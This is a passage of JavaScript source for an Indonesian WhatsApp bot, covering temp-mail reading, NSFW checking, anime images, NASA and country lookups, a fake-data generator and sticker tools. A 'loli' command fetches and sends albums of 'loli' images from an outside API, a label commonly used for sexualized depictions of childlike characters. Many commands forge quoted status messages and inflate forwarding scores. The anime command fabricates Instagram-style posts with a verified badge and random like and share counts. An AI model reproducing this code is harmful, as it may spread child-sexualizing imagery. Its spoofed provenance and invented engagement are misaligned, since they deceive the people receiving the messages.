        try {
          const pengirimPesanBacamail = msg.key.participant || msg.key.remoteJid
          const dataAkunBacamail = tempMailStore.get(pengirimPesanBacamail)
          if (!dataAkunBacamail) return reply(sock, jid, '> ⬣ ʟᴜ ʙᴇʟᴜᴍ ᴘᴜɴʏᴀ ᴛᴇᴍᴘᴍᴀɪʟ, ʙᴜᴀᴛ ᴅᴜʟᴜ ᴘᴀᴋᴀɪ : `.tempmail`', msg)
          const responTokenBacamail = await axios.post('https://api.mail.tm/token', {
            address: dataAkunBacamail.address,
            password: dataAkunBacamail.password
          })
          const aksesTokenBacamail = responTokenBacamail.data.token
          const identitasPesanBacamail = text.trim()
          const responDetailPesanBacamail = await axios.get(`https://api.mail.tm/messages/${encodeURIComponent(identitasPesanBacamail)}`, {
            headers: { Authorization: `Bearer ${aksesTokenBacamail}` }
          })
          const dataDetailPesanBacamail = responDetailPesanBacamail.data
          let teksInformasiBacamail = `> 乂 *𝗜𝗦𝗜 𝗣𝗘𝗦𝗔𝗡 𝗠𝗔𝗦𝗨𝗞*\n\n`
          teksInformasiBacamail += `╭─[ ✦ *ᴅᴇᴛᴀɪʟ ᴘᴇɴɢɪʀɪᴍ* ]\n`
          teksInformasiBacamail += `│ ⬡ ᴅᴀʀɪ : \`${dataDetailPesanBacamail.from?.address}\`\n`
          teksInformasiBacamail += `│ ⬡ ꜱᴜʙᴊᴇᴋ : \`${dataDetailPesanBacamail.subject || '(ᴛᴀɴᴘᴀ ꜱᴜʙᴊᴇᴋ)'}\`\n`
          teksInformasiBacamail += `╰─⬣\n\n`
          teksInformasiBacamail += `╭─[ ✦ *ɪꜱɪ ᴘᴇꜱᴀɴ* ]\n`
          const kontenPesanBacamail = dataDetailPesanBacamail.text ? dataDetailPesanBacamail.text : dataDetailPesanBacamail.intro || '(ᴋᴏꜱᴏɴɢ)'
          teksInformasiBacamail += `│ ${kontenPesanBacamail.split('\n').join('\n│ ')}\n`
          teksInformasiBacamail += `╰─⬣`
          const pesanInteraktifBacamail = {
            body: { text: teksInformasiBacamail.trim() },
            footer: { text: `✦ ᴛᴇᴍᴘᴍᴀɪʟ ʀᴇᴀᴅᴇʀ sʏsᴛᴇᴍ` },
            contextInfo: {
              isForwarded: true,
              forwardingScore: 9999999,
              forwardedNewsletterMessageInfo: {
                newsletterJid: config.channelId,
                newsletterName: config.channelName,
                serverMessageId: 143
              }
            },
            nativeFlowMessage: {
              buttons: [
                {
                  name: 'quick_reply',
                  buttonParamsJson: JSON.stringify({
                    display_text: `🔙 ᴋᴇᴍʙᴀʟɪ ᴋᴇ ɪɴʙᴏx ᴇᴍᴀɪʟ`,
                    id: `${config.prefix}cekmail`
                  })
                }
              ]
            }
          }
          const pesanKirimBacamail = generateWAMessageFromContent(jid, {
            viewOnceMessage: {
              message: {
                messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                interactiveMessage: pesanInteraktifBacamail
              }
            }
          }, { quoted: msg, userJid: sock.user.jid })
          await sock.relayMessage(jid, pesanKirimBacamail.message, { messageId: pesanKirimBacamail.key.id })
        } catch (errorBacamailSystem) {
          console.error(errorBacamailSystem)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ NSFWCHECK / CEKNSFW ] -----------------------\\

      case 'nsfwcheck':
      case 'ceknsfw': {
        const objekPesanNsfwCheck = Object.values(msg.message || {})
        const konteksInfoNsfwCheck = objekPesanNsfwCheck.map(nilaiPesan => nilaiPesan?.contextInfo).find(infoKonteks => infoKonteks?.quotedMessage) || {}
        const pesanTerkutipNsfwCheck = konteksInfoNsfwCheck?.quotedMessage || null
        let tautanGambarNsfwCheck = text.trim()
        if (pesanTerkutipNsfwCheck && (pesanTerkutipNsfwCheck.imageMessage || pesanTerkutipNsfwCheck.documentMessage?.mimetype?.includes('image'))) {
          const { downloadContentFromMessage } = await import('elynn-baileys')
          const aliranDataNsfwCheck = await downloadContentFromMessage(pesanTerkutipNsfwCheck.imageMessage || pesanTerkutipNsfwCheck.documentMessage, 'image')
          let bufferGambarNsfwCheck = Buffer.from([])
          for await (const potonganDataNsfwCheck of aliranDataNsfwCheck) {
            bufferGambarNsfwCheck = Buffer.concat([bufferGambarNsfwCheck, potonganDataNsfwCheck])
          }
          tautanGambarNsfwCheck = await uploadToImgBB(bufferGambarNsfwCheck)
        }
        if (!tautanGambarNsfwCheck) return reply(sock, jid, '> ⬣ ʟᴜ ʜᴀʀᴜꜱ ʀᴇᴘʟʏ ꜰᴏᴛᴏ ᴀᴛᴀᴜ ᴍᴀꜱᴜᴋɪɴ ʟɪɴᴋ ɢᴀᴍʙᴀʀɴʏᴀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ɴꜱꜰᴡᴄʜᴇᴄᴋ ʜᴛᴛᴘꜱ://ʟɪɴᴋ.ᴄᴏᴍ/ꜰᴏᴛᴏ.ᴊᴘɢ`', msg)
        try {
          const tautanApiPengecekanNsfw = `https://api.cuki.biz.id/api/tools/nsfwcheck?apikey=${cukiApiKey}&url=${encodeURIComponent(tautanGambarNsfwCheck)}`
          const responApiPengecekanNsfw = await axios.get(tautanApiPengecekanNsfw)
          if (responApiPengecekanNsfw.data && responApiPengecekanNsfw.data.statusCode === 200) {
            const dataHasilPengecekanNsfw = responApiPengecekanNsfw.data.results
            let teksHasilPengecekanNsfw = `> 乂 *ɴꜱꜰᴡ ᴄʜᴇᴄᴋᴇʀ\n\n`
            teksHasilPengecekanNsfw += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ɢᴀᴍʙᴀʀ* ]\n`
            teksHasilPengecekanNsfw += `│ ⬡ ʟᴀʙᴇʟ : \`${dataHasilPengecekanNsfw.labelName}\`\n`
            teksHasilPengecekanNsfw += `│ ⬡ ᴋᴇʏᴀᴋɪɴᴀɴ : \`${(dataHasilPengecekanNsfw.confidence * 100).toFixed(2)}%\`\n`
            teksHasilPengecekanNsfw += `╰─⬣\n\n`
            teksHasilPengecekanNsfw += `> ⬡ ɴɪʜ ʜᴀꜱɪʟ ᴘᴇɴɢᴇᴄᴇᴋᴀɴ ɢᴀᴍʙᴀʀ ʟᴜ ᴀᴍᴀɴ ᴀᴛᴀᴜ ᴇɴɢɢᴀᴋɴʏᴀ.`
            const kutipanPalsuPengecekanNsfw = { key: { fromMe: false, participant: '0@s.whatsapp.net', remoteJid: 'status@broadcast' }, message: { conversation: '𝗘𝗟𝗜𝗡𝗡 𝗕𝗢𝗧 𝗔𝗣𝗜' } }
            await sock.sendMessage(jid, {
              image: { url: tautanGambarNsfwCheck },
              caption: teksHasilPengecekanNsfw.trim(),
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              }
            }, { quoted: kutipanPalsuPengecekanNsfw })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorProsesPengecekanNsfw) {
          console.error(errorProsesPengecekanNsfw)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ LOLI ] -----------------------\\

      case 'loli': {
        try {
          const album = Array.from({ length: 4 }).map(() => ({
            image: { url: `https://api.nexray.web.id/random/loli?t=${Math.random()}` }
          }))

          let captionText = `> 乂 *ʀᴀɴᴅᴏᴍ ʟᴏʟɪ*\n\n`
          captionText += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ* ]\n`
          captionText += `│ ⬡ ᴛɪᴘᴇ : \`Loli Images\`\n`
          captionText += `│ ⬡ ᴊᴜᴍʟᴀʜ : \`${album.length} Gambar\`\n`
          captionText += `╰─⬣\n\n`
          captionText += `> ⬡ ʙᴇʀɪᴋᴜᴛ ᴀᴅᴀʟᴀʜ ᴋᴏʟᴇᴋꜱɪ ɢᴀᴍʙᴀʀ ᴀᴄᴀᴋ ʟᴏʟɪ ᴘᴇꜱᴀɴᴀɴᴍᴜ.\n\n`
          captionText += `*ᴇʟʏɴɴ ᴀɪ* — *ꜱʏꜱᴛᴇᴍ*`

          album[0].caption = captionText.trim()
          const fakeQuoted = { key: { fromMe: false, participant: '0@s.whatsapp.net', remoteJid: 'status@broadcast' }, message: { conversation: '𝗘𝗟𝗬𝗡𝗡 𝗔𝗜' } }

          await sock.sendMessage(jid, {
            album: album,
            contextInfo: {
              isForwarded: true,
              forwardingScore: 9999999,
              forwardedNewsletterMessageInfo: {
                newsletterJid: config.channelId,
                newsletterName: config.channelName,
                serverMessageId: 143
              }
            }
          }, { quoted: fakeQuoted })
        } catch (err) {
          console.error(err)
          await reply(sock, jid, config.errorMsg, msg)
        }
        await reactDone()
        break
      }

//---------------------[ WAIFU / NEKO / SHINOBU / +27 ALIAS ] -----------------------\\

case 'waifu':
    case 'neko':
    case 'shinobu':
    case 'megumin':
    case 'bully':
    case 'cuddle':
    case 'cry':
    case 'hug':
    case 'awoo':
    case 'kiss':
    case 'lick':
    case 'pat':
    case 'smug':
    case 'bonk':
    case 'yeet':
    case 'blush':
    case 'smile':
    case 'wave':
    case 'highfive':
    case 'handhold':
    case 'nom':
    case 'bite':
    case 'glomp':
    case 'slap':
    case 'kill':
    case 'happy':
    case 'wink':
    case 'poke':
    case 'dance':
    case 'cringe': {
      await reactLoading()
      try {
        const animeType = typeof cmd !== 'undefined' ? cmd : (typeof command !== 'undefined' ? command : 'waifu')
        const imageCount = 4





        class LocalAIRich extends AIRich {
          addContentPayload(text, urls, typeName) {
            this.addText(text)
            this.addPost(urls.map((url, index) => ({
              title: `${typeName.toUpperCase()} #${index + 1}`,
              subtitle: 'ELYNN AUTOMATION SYSTEM',
              username: 'elynn.ai',
              is_verified: true,
              thumbnail_url: url,
              likes_count: Math.floor(Math.random() * 500) + 100,
              comments_count: Math.floor(Math.random() * 50) + 10,
              shares_count: Math.floor(Math.random() * 30) + 5,
              post_url: url,
              source_app: 'INSTAGRAM',
              orientation: 'LANDSCAPE',
              post_type: 'IMAGE',
            })))
            return this
          }
        }

        const imageUrls = Array.from({ length: imageCount }).map(() =>
          `https://api.nexray.eu.cc/random/anime?type=${animeType}&t=${Math.random()}`
        )

        const rich = new LocalAIRich(sock)
        rich.setTitle(`> 乂 *${animeType.toUpperCase()} 𝗘𝗫𝗣𝗥𝗘𝗦𝗦𝗜𝗢𝗡*`)

        let combinedText = `> 乂 *𝗥𝗔𝗡𝗗𝗢𝗠 𝗔𝗡𝗜𝗠𝗘*\n\n` +
                           `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ* ]\n` +
                           `│ ⬡ *ᴛɪᴘᴇ:* \`${animeType.toUpperCase()}\`\n` +
                           `│ ⬡ *ᴊᴜᴍʟᴀʜ:* \`${imageCount} ᴍᴇᴅɪᴀ\`\n` +
                           `╰─⬣\n\n` +
                           `> ⬡ ʙᴇʀɪᴋᴜᴛ ᴀᴅᴀʟᴀʜ ᴋᴏʟᴇᴋꜱɪ ʀᴇᴀᴋꜱɪ ᴀɴɪᴍᴇ ᴘɪʟɪʜᴀɴᴍᴜ.\n\n` +
                           `*禮𝗘𝗟𝗬𝗡𝗡 𝗔𝗜* — *𝗦𝗬𝗦𝗧𝗘𝗠*`

        rich.addContentPayload(combinedText, imageUrls, animeType)

        const nativeCrypto = globalThis.crypto
        const rahasiaPesanPalsuBuffer = Buffer.from(Array.from(nativeCrypto.getRandomValues(new Uint8Array(32))))

        const kutipanPalsuInteraktifAcara = {
          key: {
            fromMe: false,
            participant: '0@s.whatsapp.net',
            remoteJid: jid,
            id: 'ELYNN_ANIME_CORE_' + process.hrtime.bigint().toString(36).toUpperCase()
          },
          message: {
            messageContextInfo: {
              messageSecret: rahasiaPesanPalsuBuffer,
              deviceListMetadata: {},
              deviceListMetadataVersion: 2
            },
            eventMessage: {
              name: `🌸 *${animeType.toUpperCase()} 𝗘𝗫𝗣𝗥𝗘𝗦𝗦𝗜𝗢𝗡*`,
              description: `📢 𝗳𝗲𝘁𝗰𝗵𝗲𝗱 𝗳𝗿𝗼𝗺 𝗻𝗲𝘅𝗿𝗮𝘆 𝗮𝗽𝗶\n📅 𝗮𝗻𝗶𝗺𝗲 𝗱𝗮𝘁𝗮𝗯𝗮𝘀𝗲 𝘀𝘆𝘀𝘁𝗲𝗺`,
              startTime: Math.floor(new Date().getTime() / 1000) - 3600,
              endTime: Math.floor(new Date().getTime() / 1000) + 86400,
              isCanceled: false,
              extraGuestsAllowed: true,
              location: {
                name: `ᴀɴɪᴍᴇ ᴘʀɪᴠᴀᴛᴇ ᴄᴏʀᴇ`,
                address: `https://api.nexray.eu.cc`
              }
            }
          }
        }

        await rich.send(jid, {
          forwarded: true,
          quoted: kutipanPalsuInteraktifAcara,
          contextInfo: {
            forwardedNewsletterMessageInfo: {
              newsletterJid: config.channelId,
              newsletterName: config.channelName,
              serverMessageId: 143
            }
          }
        })

      } catch (err) {
        console.error(err)
        await reply(sock, jid, `> ❌ *... ᴇʀʀᴏʀ:* ${err.message || err}`, msg)
      } finally {
        await reactDone()
      }
      break
    }

      //---------------------[ NASA / NASALANDSAT ] -----------------------\\

      case 'nasa':
      case 'nasalandsat': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ɴᴀᴍᴀ ʟᴏᴋᴀꜱɪ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴄᴀʀɪ ɢᴀᴍʙᴀʀ ɴᴀꜱᴀ ʟᴀɴᴅꜱᴀᴛɴʏᴀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ɴᴀꜱᴀ ᴊᴀᴋᴀʀᴛᴀ`', msg)
        try {
          const tautanApiPencarianNasaLandsat = `https://api.cuki.biz.id/api/tools/nasa-landsat?apikey=${cukiApiKey}&name=${encodeURIComponent(text.trim())}`
          const kutipanPalsuPencarianNasaLandsat = { key: { fromMe: false, participant: '0@s.whatsapp.net', remoteJid: 'status@broadcast' }, message: { conversation: '𝗘𝗟𝗜𝗡𝗡 𝗕𝗢𝗧 𝗔𝗣𝗜' } }
          await sock.sendMessage(jid, {
            image: { url: tautanApiPencarianNasaLandsat },
            caption: `> 乂 *ɴᴀꜱᴀ ʟᴀɴᴅꜱᴀᴛ\n> ⬡ ʟᴏᴋᴀꜱɪ : \`${text.trim().toUpperCase()}\`\n> ⬡ ɴɪʜ ɢᴡ ᴅᴀᴘᴇᴛɪɴ ɢᴀᴍʙᴀʀ ᴄɪᴛʀᴀ ꜱᴀᴛᴇʟɪᴛ ᴅᴀʀɪ ɴᴀꜱᴀ ʙᴜᴀᴛ ʟᴏᴋᴀꜱɪ ɪᴛᴜ.`,
            contextInfo: {
              isForwarded: true,
              forwardingScore: 9999999,
              forwardedNewsletterMessageInfo: {
                newsletterJid: config.channelId,
                newsletterName: config.channelName,
                serverMessageId: 143
              }
            }
          }, { quoted: kutipanPalsuPencarianNasaLandsat })
        } catch (errorProsesPencarianNasaLandsat) {
          console.error(errorProsesPencarianNasaLandsat)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

            //---------------------[ INFONEGARA / NEGARA ] -----------------------\\

            case 'infonegara':
      case 'negara': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ɴᴀᴍᴀ ɴᴇɢᴀʀᴀ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴄᴀʀɪ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ɪɴꜰᴏɴᴇɢᴀʀᴀ ɪɴᴅᴏɴᴇꜱɪᴀ`', msg)
        try {
          const tautanApiInformasiNegara = `https://api.cuki.biz.id/api/tools/infonegara?apikey=${cukiApiKey}&name=${encodeURIComponent(text.trim())}`
          const responApiInformasiNegara = await axios.get(tautanApiInformasiNegara)
          if (responApiInformasiNegara.data && responApiInformasiNegara.data.statusCode === 200 && responApiInformasiNegara.data.status) {
            const dataInformasiNegaraLengkap = responApiInformasiNegara.data.data
            let teksHasilInformasiNegara = `> 乂 *𝗜𝗡𝗙𝗢 𝗡𝗘𝗚𝗔𝗥𝗔\n\n`
            teksHasilInformasiNegara += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ᴜᴍᴜᴍ* ]\n`
            teksHasilInformasiNegara += `│ ⬡ ɴᴀᴍᴀ : \`${dataInformasiNegaraLengkap.name}\`\n`
            teksHasilInformasiNegara += `│ ⬡ ɪʙᴜ ᴋᴏᴛᴀ : \`${dataInformasiNegaraLengkap.capital}\`\n`
            teksHasilInformasiNegara += `│ ⬡ ʙᴇɴᴜᴀ : \`${dataInformasiNegaraLengkap.continent.name} ${dataInformasiNegaraLengkap.continent.emoji}\`\n`
            teksHasilInformasiNegara += `│ ⬡ ᴋᴏᴅᴇ ᴛᴇʟᴇᴘᴏɴ : \`${dataInformasiNegaraLengkap.phoneCode}\`\n`
            teksHasilInformasiNegara += `│ ⬡ ᴍᴀᴛᴀ ᴜᴀɴɢ : \`${dataInformasiNegaraLengkap.currency}\`\n`
            teksHasilInformasiNegara += `│ ⬡ ʙᴇɴᴛᴜᴋ ɴᴇɢᴀʀᴀ : \`${dataInformasiNegaraLengkap.constitutionalForm}\`\n`
            teksHasilInformasiNegara += `│ ⬡ ᴘᴏꜱɪꜱɪ ᴍᴇɴɢᴇᴍᴜᴅɪ : \`${dataInformasiNegaraLengkap.drivingSide === 'left' ? 'ᴋɪʀɪ' : 'ᴋᴀɴᴀɴ'}\`\n`
            teksHasilInformasiNegara += `╰─⬣\n\n`
            teksHasilInformasiNegara += `> ⬡ ɴɪʜ ɢᴡ ᴋᴀꜱɪʜ ᴅᴀᴛᴀ ɴᴇɢᴀʀᴀ ʏᴀɴɢ ʟᴜ ᴄᴀʀɪ, ʟᴇɴɢᴋᴀᴘ ꜱᴀᴍᴀ ʙᴇɴᴅᴇʀᴀɴʏᴀ.`
            const gambarBenderaNegaraBuffer = await prepareWAMessageMedia({ image: { url: dataInformasiNegaraLengkap.flag } }, { upload: sock.waUploadToServer })
            const pesanInteraktifInformasiNegara = {
              body: { text: teksHasilInformasiNegara.trim() },
              footer: { text: `✦ ɪɴꜰᴏ ɴᴇɢᴀʀᴀ sᴇᴀʀᴄʜ` },
              header: {
                title: '',
                subtitle: '',
                hasMediaAttachment: true,
                imageMessage: gambarBenderaNegaraBuffer.imageMessage
              },
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              },
              nativeFlowMessage: {
                buttons: [
                  {
                    name: 'cta_url',
                    buttonParamsJson: JSON.stringify({
                      display_text: `🗺️ ʙᴜᴋᴀ ɢᴏᴏɢʟᴇ ᴍᴀᴘꜱ`,
                      url: dataInformasiNegaraLengkap.googleMapsLink,
                      merchant_url: dataInformasiNegaraLengkap.googleMapsLink
                    })
                  }
                ]
              }
            }
            const kutipanPalsuInformasiNegara = { key: { fromMe: false, participant: '0@s.whatsapp.net', remoteJid: 'status@broadcast' }, message: { conversation: '𝗘𝗟𝗜𝗡𝗡 𝗕𝗢𝗧 𝗔𝗣𝗜' } }
            const pesanKirimInformasiNegara = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: pesanInteraktifInformasiNegara
                }
              }
            }, { quoted: kutipanPalsuInformasiNegara, userJid: sock.user.jid })
            await sock.relayMessage(jid, pesanKirimInformasiNegara.message, { messageId: pesanKirimInformasiNegara.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorProsesInformasiNegara) {
          console.error(errorProsesInformasiNegara)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ FAKEDATA / DATAFAKE ] -----------------------\\

      case 'fakedata':
      case 'datafake': {
        const tipeDataPalsuYangDicari = text.trim() || 'person'
        try {
          const tautanApiGeneratorDataPalsu = `https://api.cuki.biz.id/api/tools/fakedata?apikey=${cukiApiKey}&type=${encodeURIComponent(tipeDataPalsuYangDicari)}&count=3`
          const responApiGeneratorDataPalsu = await axios.get(tautanApiGeneratorDataPalsu)
          if (responApiGeneratorDataPalsu.data && responApiGeneratorDataPalsu.data.statusCode === 200 && responApiGeneratorDataPalsu.data.status) {
            const arrayDataPalsuYangDihasilkan = responApiGeneratorDataPalsu.data.data
            let teksHasilGeneratorDataPalsu = `> 乂 *ꜰᴀᴋᴇ ᴅᴀᴛᴀ\n\n`
            teksHasilGeneratorDataPalsu += `> ⬡ ᴛɪᴘᴇ : \`${responApiGeneratorDataPalsu.data.type.toUpperCase()}\`\n`
            teksHasilGeneratorDataPalsu += `> ⬡ ᴊᴜᴍʟᴀʜ : \`${arrayDataPalsuYangDihasilkan.length}\`\n\n`
            arrayDataPalsuYangDihasilkan.forEach((dataPalsuSatuan, indeksDataPalsu) => {
              teksHasilGeneratorDataPalsu += `╭─[ ✦ *ᴅᴀᴛᴀ ᴋᴇ-${indeksDataPalsu + 1}* ]\n`
              for (const kunciAtributDataPalsu in dataPalsuSatuan) {
                if (kunciAtributDataPalsu !== 'avatar' && typeof dataPalsuSatuan[kunciAtributDataPalsu] !== 'object') {
                   teksHasilGeneratorDataPalsu += `│ ⬡ ${kunciAtributDataPalsu.toUpperCase()} : \`${dataPalsuSatuan[kunciAtributDataPalsu]}\`\n`
                }
              }
              teksHasilGeneratorDataPalsu += `╰─⬣\n\n`
            })
            teksHasilGeneratorDataPalsu += `> ⬡ ɴɪʜ ɢᴡ ʙᴜᴀᴛɪɴ ᴅᴀᴛᴀ ᴘᴀʟꜱᴜ ꜱᴇꜱᴜᴀɪ ʀᴇǫᴜᴇꜱᴛ ʟᴜ.`
            const kutipanPalsuGeneratorDataPalsu = { key: { fromMe: false, participant: '0@s.whatsapp.net', remoteJid: 'status@broadcast' }, message: { conversation: '𝗘𝗟𝗜𝗡𝗡 𝗕𝗢𝗧 𝗔𝗣𝗜' } }
            await sock.sendMessage(jid, {
              text: teksHasilGeneratorDataPalsu.trim(),
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              }
            }, { quoted: kutipanPalsuGeneratorDataPalsu })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorProsesGeneratorDataPalsu) {
          console.error(errorProsesGeneratorDataPalsu)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ S / STICKER ] -----------------------\\

      case 'sticker':
      case 's': {
        try {
          const { downloadContentFromMessage } = await import('elynn-baileys')
          const currentContent = unwrapMessageContent(msg.message) || {}
          const quotedContext = Object.values(currentContent)
            .map(value => value?.contextInfo)
            .find(context => context?.quotedMessage) || null
          const quotedContent = quotedContext?.quotedMessage
            ? (unwrapMessageContent(quotedContext.quotedMessage) || quotedContext.quotedMessage)
            : {}

          const sources = [
            { node: currentContent.imageMessage, type: 'image' },
            { node: currentContent.videoMessage, type: 'video' },
            { node: currentContent.documentMessage?.mimetype?.startsWith('image/') ? currentContent.documentMessage : null, type: 'document-image' },
            { node: currentContent.documentMessage?.mimetype?.startsWith('video/') ? currentContent.documentMessage : null, type: 'document-video' },
            { node: quotedContent.imageMessage, type: 'image' },
            { node: quotedContent.videoMessage, type: 'video' },
            { node: quotedContent.documentMessage?.mimetype?.startsWith('image/') ? quotedContent.documentMessage : null, type: 'document-image' },
            { node: quotedContent.documentMessage?.mimetype?.startsWith('video/') ? quotedContent.documentMessage : null, type: 'document-video' },
            { node: quotedContent.stickerMessage, type: 'sticker' }
          ]
          const selected = sources.find(item => item.node)

          if (!selected) {
            await sendDarkFeatureCard(sock, jid, {
              title: '🌟 𝗦𝗧𝗜𝗖𝗞𝗘𝗥 𝗠𝗔𝗞𝗘𝗥',
              subtitle: 'ɪᴍᴀɢᴇ • ᴠɪᴅᴇᴏ • ʀᴇᴘᴀᴄᴋ',
              body: `Kirim atau reply gambar/video lalu ketik *${prefix}s*.\n\nVideo panjang otomatis dipotong menjadi 6 detik dan dikompresi agar dapat dikirim sebagai sticker animasi.`,
              footer: 'Mendukung image, video, document media, dan sticker',
              buttonId: `${prefix}stickermenu`,
              buttonText: '◉ 𝗦𝗧𝗜𝗖𝗞𝗘𝗥 𝗠𝗘𝗡𝗨',
              quoted: msg
            })
            break
          }

          await reactLoading()
          const streamType = selected.type.startsWith('document') ? 'document' : selected.type
          const stream = await downloadContentFromMessage(selected.node, streamType)
          let mediaBuffer = Buffer.alloc(0)
          for await (const chunk of stream) {
            mediaBuffer = Buffer.concat([mediaBuffer, chunk])
            if (mediaBuffer.length > 25 * 1024 * 1024) throw new Error('media terlalu besar; maksimal 25 MB')
          }
          if (!mediaBuffer.length) throw new Error('media kosong atau gagal diunduh')

          const packname = config.sticker?.packname || 'ElynnBot Stickers'
          const author = config.sticker?.author || 'elynn'
          let stickerBuffer
          if (selected.type === 'sticker') {
            stickerBuffer = addExifToSticker(mediaBuffer, packname, author)
          } else if (selected.type === 'video' || selected.type === 'document-video') {
            stickerBuffer = await videoBufferToSticker(mediaBuffer, packname, author)
          } else {
            stickerBuffer = await imageBufferToSticker(mediaBuffer, packname, author)
          }

          await sock.sendMessage(jid, { sticker: stickerBuffer }, { quoted: msg })
          await reactDone()
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          await reply(sock, jid, `Sticker gagal: ${apiErrorDetail(err)}`, msg)
          await reactDone()
        }
        break
      }

      //---------------------[ SWM ] -----------------------\\

      case 'swm': {






        try {
          const { downloadContentFromMessage } = await import('elynn-baileys')

          const _vals2 = Object.values(realMsg || {})
          const _quotedCtx2 = _vals2.map(v => v?.contextInfo).find(c => c?.quotedMessage)?.quotedMessage || null

          const srcSticker = _quotedCtx2?.stickerMessage || null
          const srcImg = _quotedCtx2?.imageMessage || realMsg?.imageMessage || null

          if (!srcSticker && !srcImg) {
            return reply(sock, jid, `> ⬣ *ꜱᴇᴛ ᴡᴀᴛᴇʀᴍᴀʀᴋ ꜱᴛɪᴄᴋᴇʀ*\n> ⬡ ʀᴇᴘʟʏ ꜱᴛɪᴄᴋᴇʀ ᴀᴛᴀᴜ ɢᴀᴍʙᴀʀ ᴅᴇɴɢᴀɴ ᴄᴀᴘᴛɪᴏɴ \`.swm\`\n> ⬡ ꜰᴏʀᴍᴀᴛ :\n>   \`.swm\`\n>   \`.swm NamaPack\`\n>   \`.swm NamaPack | NamaAuthor\` — ꜱᴇᴛ ᴘᴀᴄᴋɴᴀᴍᴇ & ᴀᴜᴛʜᴏʀ`, msg)
          }

          await reactLoading()


          let newPackname = config.sticker?.packname || 'ElynnBot Stickers'
          let newAuthor = config.sticker?.author || 'elynn'

          if (text.trim()) {
            if (text.includes('|')) {
              const parts = text.split('|')
              newPackname = parts[0].trim() || newPackname
              newAuthor = parts[1].trim() || newAuthor
            } else {
              newPackname = text.trim()
            }
          }

          let mediaBuf
          if (srcSticker) {
            const stickerStream = await downloadContentFromMessage(srcSticker, 'sticker')
            let buf = Buffer.from([])
            for await (const chunk of stickerStream) { buf = Buffer.concat([buf, chunk]) }
            mediaBuf = buf
          } else {
            const imgStream = await downloadContentFromMessage(srcImg, 'image')
            let buf = Buffer.from([])
            for await (const chunk of imgStream) { buf = Buffer.concat([buf, chunk]) }
            const sharpMod = await import('sharp')
            const sharp = sharpMod.default || sharpMod
            mediaBuf = await sharp(buf)
              .resize(512, 512, { fit: 'contain', background: { r: 0, g: 0, b: 0, alpha: 0 } })
              .webp({ quality: 80 })
              .toBuffer()
          }

          const renamedBuf = addExifToSticker(mediaBuf, newPackname, newAuthor)
          await sock.sendMessage(jid, { sticker: renamedBuf }, { quoted: msg })

